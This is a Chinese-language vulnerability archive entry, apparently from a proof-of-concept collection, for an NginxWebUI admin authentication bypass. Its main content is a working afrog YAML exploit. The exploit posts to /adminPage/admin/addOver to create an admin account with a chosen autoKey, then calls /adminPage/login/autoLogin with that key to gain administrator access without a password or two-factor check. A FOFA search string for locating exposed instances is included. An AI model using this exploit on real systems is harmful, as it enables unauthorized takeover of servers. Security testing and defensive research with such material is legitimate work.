---
title: 'nginxwebui-admin-bypass: NginxWebUI admin认证绕过（全版本通杀）'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nginxwebui
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginxwebui-admin-bypass.yaml
biupoc_url: https://poc.biu.life/ti/OK-eOhNu7crCJsZtdRUcPhNb_ugwdmk6WFuQ7ks9u3uWooi4YNKZxXHP2P5VLwBGRFNTNLA6oi1hyNJTeVlsodcqbzReCVO28_SgU0LDoDVYiVcjAvFbEaFiDXi-YTU
references:
- https://github.com/cym1102/nginxWebUI/issues/116
- https://cn-sec.com/archives/1840433.html
- https://cn-sec.com/archives/tag/nginxwebui
- https://vuls.vercel.app/PeiQi/wiki/webapp/nginxWebUI/nginxWebUI%20cmdOver%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/m0_49025459/article/details/131454143
---

# nginxwebui-admin-bypass: NginxWebUI admin认证绕过（全版本通杀）

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OK-eOhNu7crCJsZtdRUcPhNb_ugwdmk6WFuQ7ks9u3uWooi4YNKZxXHP2P5VLwBGRFNTNLA6oi1hyNJTeVlsodcqbzReCVO28_SgU0LDoDVYiVcjAvFbEaFiDXi-YTU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginxwebui
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Admin类型注入autoKey绕过认证、绕过密码和Google认证获取管理员权限fofa: app="nginxWebUI"

## PoC

```yaml
id: nginxwebui-admin-bypass

info:
  name: NginxWebUI admin认证绕过（全版本通杀）
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Admin类型注入autoKey绕过认证、绕过密码和Google认证获取管理员权限
    fofa: app="nginxWebUI"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzU0MzkzOTYzOQ==&mid=2247488355&idx=1&sn=f18e4e4e83a9c7a16f2a8f4042f03c5a
  tags: nginxwebui,bypass
  created: 2023/11/28

rules:
  r0:
    request:
      method: POST
      path: /adminPage/admin/addOver
      body: |
        id=&name=test&api=false&type=0&autoKey=111111&parentId=
    expression: response.status == 200 && response.body.bcontains(b'"success":true') && response.body.bcontains(b'"status":200')
  r1:
    request:
      method: POST
      path: /adminPage/login/autoLogin?autoKey=111111
    expression: response.status == 200 && response.body.bcontains(b'"success":true') && response.body.bcontains(b'"status":200') && response.body.bcontains(b'"obj"') && response.body.bcontains(b'"autoKey":"111111"')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_nginxwebui-admin-bypass-nginxwebui-admin认证绕过-全版本通杀.yaml`](../../pocs/2025/2025_nginxwebui-admin-bypass-nginxwebui-admin认证绕过-全版本通杀.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nginxwebui-admin-bypass.yaml
- https://github.com/cym1102/nginxWebUI/issues/116
- https://cn-sec.com/archives/1840433.html
- https://cn-sec.com/archives/tag/nginxwebui
- https://vuls.vercel.app/PeiQi/wiki/webapp/nginxWebUI/nginxWebUI%20cmdOver%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/m0_49025459/article/details/131454143
